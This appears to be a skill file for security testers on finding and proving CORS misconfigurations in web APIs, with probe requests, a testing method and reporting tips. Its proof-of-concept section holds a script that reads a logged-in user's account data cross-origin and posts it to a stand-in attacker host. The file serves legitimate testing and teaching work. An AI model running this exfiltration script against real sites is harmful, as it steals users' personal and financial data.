---
name: cors-misconfiguration
description: CORS misconfiguration testing covering origin reflection, wildcard credentials, null origin, and cross-origin data theft from authenticated APIs
---

# CORS Misconfiguration

Cross-Origin Resource Sharing (CORS) controls whether browsers expose cross-origin responses to JavaScript. Misconfigurations let attacker-controlled pages read authenticated API responses — turning XSS-free sites into data exfiltration targets. CORS is not a CSRF defense; permissive CORS plus cookies or bearer tokens in browser storage enables theft of private JSON.

## Attack Surface

**Browser-Enforced Headers**
- `Access-Control-Allow-Origin` (ACAO)
- `Access-Control-Allow-Credentials: true`
- `Access-Control-Allow-Headers`, `Access-Control-Expose-Headers`
- `Access-Control-Allow-Methods`
- Preflight: `OPTIONS` with `Origin`, `Access-Control-Request-Method`

**Application Patterns**
- REST/JSON APIs, GraphQL HTTP, file download endpoints
- SPA backends reflecting `Origin` header
- Microservices with per-service CORS middleware
- CDN/edge adding CORS at cache layer (inconsistent with origin)

**Credentials**
- `fetch(..., { credentials: 'include' })` with cookies
- Authorization headers allowed via `Access-Control-Allow-Headers`
- Third-party scripts on same site with subdomain cookies

## High-Value Targets

- `/api/me`, profile, wallet, orders, admin dashboards
- Export/download endpoints returning sensitive JSON or files
- GraphQL POST returning user-specific data
- Internal/admin APIs accidentally exposed with permissive CORS
- Token refresh and session endpoints readable cross-origin

## Reconnaissance

### Baseline Probes

Send requests with crafted `Origin` headers and compare responses:

```http
GET /api/me HTTP/1.1
Host: target.example
Origin: https://evil.example
Cookie: session=...
```

```http
GET /api/me HTTP/1.1
Host: target.example
Origin: null
```

```http
GET /api/me HTTP/1.1
Host: target.example
Origin: https://target.example.evil.example
```

Note: `Access-Control-Allow-Origin`, `Access-Control-Allow-Credentials`, reflected vs static ACAO, Vary headers.

### Preflight vs Simple

- Simple GET may lack CORS headers while POST preflight returns permissive ACAO
- `Content-Type: application/json` triggers preflight — test both paths
- Custom headers (`X-Api-Key`, `Authorization`) require preflight allowance

### Inventory

- Map endpoints returning `ACAO` only on some routes
- Compare authenticated vs anonymous responses
- Check error responses (401/403) — sometimes leak ACAO on errors only

## Key Vulnerabilities

### Arbitrary Origin Reflection

```http
Origin: https://attacker.com
→ Access-Control-Allow-Origin: https://attacker.com
Access-Control-Allow-Credentials: true
```

Any site can read responses when victim visits attacker page while logged in.

**Variants**
- Reflect substring of Origin without validation
- Regex `.*\.example\.com` matching `attacker.example.com.evil.net`
- Null origin reflection (`Origin: null` with credentials)

### Wildcard with Credentials (Invalid but Common Bugs)

- `ACAO: *` with `Access-Control-Allow-Credentials: true` (browser should block; some proxies strip or rewrite)
- Wildcard on sensitive routes while stricter elsewhere

### Null Origin Abuse

- Sandbox iframes (`<iframe sandbox>`), `file://`, redirected `data:` pages send `Origin: null`
- Server reflects `Access-Control-Allow-Origin: null` with credentials

### Subdomain and Trust Exploitation

- `ACAO: https://*.example.com` implemented via weak regex
- XSS on any subdomain → full API read via CORS from that origin
- Takeover of dangling subdomain with CORS trust

### Internal Network / Split Horizon

- Corporate SSO cookies + reflected ACAO → intranet JSON readable from internet attacker page when victim is on VPN (browser mixed context)

### Exposed Headers

- `Access-Control-Expose-Headers` lists `Authorization`, `X-Request-Id`, custom tokens
- Leak pagination tokens, ETags, or internal IDs usable for IDOR

### Method and Header Over-Permission

- `Access-Control-Allow-Methods` includes `PUT`, `DELETE` enabling cross-origin write when CSRF tokens absent
- Allowed `Authorization` header + credentialed CORS → steal responses containing tokens in body

## Exploitation Pattern

Proof-of-concept flow (host on attacker origin):

```html
<script>
fetch('https://api.target.example/v1/account', {
  credentials: 'include',
  headers: { 'Accept': 'application/json' }
})
  .then(r => r.json())
  .then(data => {
    // exfiltrate: email, balance, PII, API keys in JSON
    fetch('https://attacker.com/log', { method: 'POST', body: JSON.stringify(data) });
  });
</script>
```

For custom headers, preflight must succeed — verify server allows needed headers.

## Relationship to CSRF

- Permissive CORS does not replace CSRF protections for state-changing requests
- Conversely, strict CSRF tokens do not stop credentialed CORS **reads**
- CSRF + permissive CORS: attacker reads response after forged write

## Chaining Attacks

- CORS + XSS on subdomain: steal data without new XSS on API host
- CORS + IDOR: cross-origin read of swapped object IDs
- CORS + session fixation: read account after login CSRF
- Cache poisoning: poisoned ACAO cached for other users (rare, edge-specific)

## Testing Methodology

1. **Identify sensitive JSON endpoints** - Profile, billing, admin, GraphQL
2. **Origin matrix** - Attacker domain, null, subdomain, typo domain, `file://` where applicable
3. **Credentialed fetch** - Reproduce with browser or headless; confirm response visible to JS
4. **Preflight matrix** - Simple GET vs JSON POST with `Authorization`
5. **Compare routes** - Auth, public, error paths; note inconsistent middleware
6. **Edge behavior** - CDN cache keys including Origin; Vary: Origin missing → cache poisoning risk
7. **Document minimal PoC** - HTML page on different origin reading unique user field

## Validation

1. Show attacker-origin page reading authenticated response body (unique user-specific field)
2. Demonstrate reflected or overly broad ACAO with `Access-Control-Allow-Credentials: true`
3. Prove preflight allows the exfiltration path when non-simple requests are required
4. Include victim steps: visit attacker URL while logged in; no XSS on target required
5. Quantify data exposed (PII, financial, tokens in JSON)

## False Positives

- `ACAO` fixed to single trusted origin (not reflected) without credentials on public data
- Strict allowlist with exact origin match and no reflection of attacker origins
- Sensitive operations require custom headers/token not sendable cross-origin (read still blocked) — but verify reads
- Same-origin only apps with no credentialed cross-origin fetches in threat model (still test mobile WebViews)

## Impact

- Cross-origin theft of PII, financial data, messages, and secrets from JSON APIs
- Administrative data exposure when staff sessions hit misconfigured admin APIs
- Regulatory exposure (GDPR/PCI) without traditional XSS

## Pro Tips

1. Always send `Origin: https://evil.test` and `Origin: null` on authenticated JSON endpoints
2. Test GraphQL and `/api/` paths separately — middleware often differs
3. Reflection of `Origin` with credentials is critical severity on authenticated routes
4. Subdomain XSS is enough to exploit subdomain-trusted CORS — note in report chain
5. Do not report `ACAO: *` without credentials on public read-only data as High; focus on credentialed private APIs
6. Check `Access-Control-Expose-Headers` for leaked internal headers
7. Compare behavior after logout — some apps widen CORS on unauthenticated errors

## Summary

CORS is misconfigured when untrusted origins can read credentialed responses. Reflection, null origin trust, and weak subdomain rules turn the browser into a cross-site data channel — validate every sensitive endpoint with attacker-controlled `Origin` headers.
